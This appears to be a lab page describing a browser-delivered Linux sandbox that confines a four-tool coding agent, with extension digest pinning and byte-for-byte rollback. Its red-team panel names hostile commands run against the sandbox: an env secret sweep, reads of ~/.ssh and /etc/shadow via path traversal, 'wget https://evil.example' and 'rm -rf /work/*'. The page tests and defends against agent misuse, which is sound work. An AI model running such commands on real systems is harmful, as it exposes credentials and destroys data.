---
title: "pi sandboxed vm harness: 4-tool coding agent in linux 7.x"
seotitle: "Pi Sandboxed VM Harness — Minimalist 4-Tool Coding Agent in Browser Linux 7.x"
description: "Run a minimalist pi-style coding agent (read, write, edit, bash), branching session tree, and SHA-256 digest-pinned extensions inside an offline browser-delivered Unkernel Linux 7.x Worker with zero API keys in the guest."
date: 2026-12-02T22:30:00Z
weight: 40
draft: false
authors:
  - paulkinlan
lab_status: "experiment"
layer: "10. Browser-Delivered VMs & Container Fabrics"
why: "Coding agents that invoke shell commands directly on a developer workstation inherit host environment variables, SSH keys, ambient disk write access, and outbound network sockets. Moving tool execution into an offline browser-delivered [Unkernel](https://unkernel.dev/) Linux 7.x Dedicated Worker keeps model inference and credentials outside the guest VM while exposing only four narrow tools (`read`, `write`, `edit`, `bash`)."
enables: "Zero-install coding agent sandboxes delivered by URL: inspect unfamiliar repositories, execute real POSIX `awk`/`sed`/`sh` test suites, branch or rewind tool sessions across workspace checkpoints, verify extensions by SHA-256 digest before registration, and roll back destructive guest commands byte-for-byte in one click."
how_it_works:
  - "Click **Run Full 4-Tool Pi Loop** to boot real Linux 7.x inside `public/pi-vm-worker.js` (`112 MiB`, `net: undefined`, 9p `MemoryFs` at `/work`), read `/work/calc.awk`, reproduce the failing `sh /work/run-tests.sh` run, apply a surgical `edit` (`qty > 5` to `qty >= 5`), and confirm exit code `0`—recording every turn into an interactive **Session Tree** with **Rewind & Branch** controls."
  - "Switch the host-side **Model Reasoning Backend** between the zero-key **Deterministic Scripted Pi Loop**, [Port Authority AI Router](https://port-authority.dev/ai-router/) (`https://llmchannel.dev/router.js`), Chrome Built-in `LanguageModel`, or local Ollama (`http://localhost:11434`)—none of which pass credentials into the Linux guest."
  - "Run **Verify & Register Pinned `csv_audit`** versus **Attempt 1-Byte Tampered Extension** to inspect Web Crypto `SHA-256` digest verification before tool registration, then run the verified extension inside Linux 7.x."
  - "Trigger **Run All 4 Live Attacks** in the **Hostile Repo Red-Team** panel (`env` secret sweep, `~/.ssh` & `/work/../../etc/shadow` traversal, `wget https://evil.example`, and `rm -rf /work/*`), then click **1-Click Pre-Task Rollback** to prove byte-for-byte SHA-256 restoration and review the **Browser VM vs. Native Pi CLI Compatibility Matrix**."
inspiration_posts:
  - title: "extensible web apps"
    href: "/extensible-web-apps/"
  - title: "the browser is the sandbox"
    href: "/the-browser-is-the-sandbox/"
hypothesis:
  claim: "Modeled on Mario Zechner's minimalist `pi` architecture, splitting model orchestration and credentials in the host tab from 4-tool execution inside an offline browser-delivered Linux 7.x Worker eliminates host key exposure, ambient disk access, and outbound exfiltration for POSIX shell tasks without requiring server containers."
  confirm_signal: "The 4-tool loop fixes `/work/calc.awk` and flips `sh /work/run-tests.sh` from exit `1` to exit `0` inside real Linux 7.x; a 1-byte tampered extension is rejected by `SubtleCrypto` SHA-256 before registration; guest `env` exposes `0` secret keys; `wget` fails under `net: undefined`; and `rm -rf /work/*` restores byte-for-byte with an identical pre-task SHA-256."
  falsify_signal: "The bundled ~12.8 MB BusyBox `unkernel.wasm` image runs `sh`, `awk`, `sed`, `grep`, and `sha256sum` immediately, but full developer toolchains (`node`/`npm`, `git`, native C/Rust builds, or long-lived daemons) still require mounting an Alpine/Debian EROFS distro image, adding a Wisp proxy for package egress, and enabling COOP/COEP cross-origin isolation for SMP builds."
glossary:
  - term: "Pi Minimalist Coding Agent"
    href: "https://pi.dev/"
    summary: "Mario Zechner's minimalist coding agent design built around four core tools (`read`, `write`, `edit`, `bash`), tree-structured branching sessions, and explicit extensions."
  - term: "Unkernel (Linux 7.x on WebAssembly)"
    href: "https://unkernel.dev/"
    summary: "A compiled Linux 7.x kernel with real MMU, `fork()`, `/proc`, and 9p host mounts packaged as a single `unkernel.wasm` module executing aarch64 userland binaries in browser Workers."
  - term: "WebAssembly JSPI (WebAssembly.Suspending)"
    href: "https://github.com/WebAssembly/js-promise-integration"
    summary: "JavaScript Promise Integration enabling synchronous-looking kernel I/O inside WebAssembly to suspend cleanly on async browser operations."
  - term: "Plan 9 (9p) Filesystem & MemoryFs"
    href: "https://docs.kernel.org/filesystems/9p.html"
    summary: "Virtual filesystem protocol used by Unkernel over vsock to expose an isolated in-memory `/work` workspace to Linux without touching the host disk."
  - term: "SubtleCrypto.digest(\"SHA-256\")"
    href: "https://developer.mozilla.org/en-US/docs/Web/API/SubtleCrypto/digest"
    summary: "Web Crypto hashing primitive used here to pin custom Pi extensions by digest before registration and verify byte-for-byte workspace rollback."
  - term: "Port Authority AI Router (llmchannel.dev)"
    href: "https://port-authority.dev/ai-router/"
    summary: "Browser `MessagePort` router providing OpenAI-compatible Chat Completions access to a user-selected model in the host tab without placing raw API keys inside the page or guest VM."
open_questions:
  - "How fast can an on-demand HTTP-range Alpine or Debian EROFS image mount over 9p + OPFS before developer wait times rival remote cloud sandboxes?"
  - "Can capability-scoped Wisp network policies allow `npm` or `git fetch` to a single allowlisted repository while blocking arbitrary outbound exfiltration from guest `bash`?"
iterations:
  - date: "2026-12-02"
    summary: "Shipped real Unkernel 0.3.0-261202-b033dc7 Linux 7.x Dedicated Worker Pi harness with 4 core tools, branching Session Tree with snapshot rewind, SHA-256 digest-pinned extension gate, 4 live red-team attacks + 1-click byte-for-byte rollback, and Browser VM vs. Native Pi CLI compatibility matrix."
related_labs:
  - title: "slice capability mesh"
    href: "/labs/browser-containment/slice-capability-mesh/"
    note: "Pairs opaque sandbox isolation with narrow revocable storage slices."
  - title: "malleable worker plugin shell"
    href: "/labs/agent-meshes/malleable-worker-shell/"
    note: "Runs untrusted extensions inside isolated Web Workers under host permission toggles."
live_url: "https://pi-sandboxed-vm-harness.kinlan-test.workers.dev"
repo_url: "https://github.com/PaulKinlan/pi-sandboxed-vm-harness"
embed_height: 820
embed_allow: "language-model; clipboard-write"
primitives:
  - "Unkernel Linux 7.x (Wasm + JSPI)"
  - "9p MemoryFs Workspace Mount"
  - "4-Tool Pi Loop (read/write/edit/bash)"
  - "Branching Session Tree"
  - "SubtleCrypto SHA-256 Digest Pinning"
  - "Port Authority / Chrome AI / Ollama Host Inference"
graduated_post: ""
---

## Under the hood

[Pi Sandboxed VM Harness](https://pi-sandboxed-vm-harness.kinlan-test.workers.dev) ([source on GitHub](https://github.com/PaulKinlan/pi-sandboxed-vm-harness)) separates model reasoning and session state in the host browser tab (`public/app.js`, `public/lib/pi-tools.js`) from POSIX execution inside a Dedicated Web Worker (`public/pi-vm-worker.js`). The Worker imports `unkernel@0.3.0-261202-b033dc7` from immutable Cloudflare static assets (`/vendor/unkernel/0.3.0-261202-b033dc7/`) and boots Linux 7.x with `memoryMiB: 112`, `net: undefined`, and a 9p `MemoryFs` mounted at `/work` seeded with `calc.awk` (containing a planted `qty > 5` boundary bug), `data.csv`, `run-tests.sh`, and `README.md`.

Every file mutation (`write`, `edit`, and 1-click rollback) runs through the guest so Linux's 9p page cache and the host `MemoryFs` remain immediately coherent without waiting on the 1-second `metatimeout=1000` window. Extensions are checked against `PINNED_EXTENSION_SHA256` with `crypto.subtle.digest("SHA-256")` before any custom tool is registered, and every session turn records a workspace SHA-256 snapshot so branching or rolling back after a destructive `rm -rf /work/*` restores `/work` byte-for-byte.
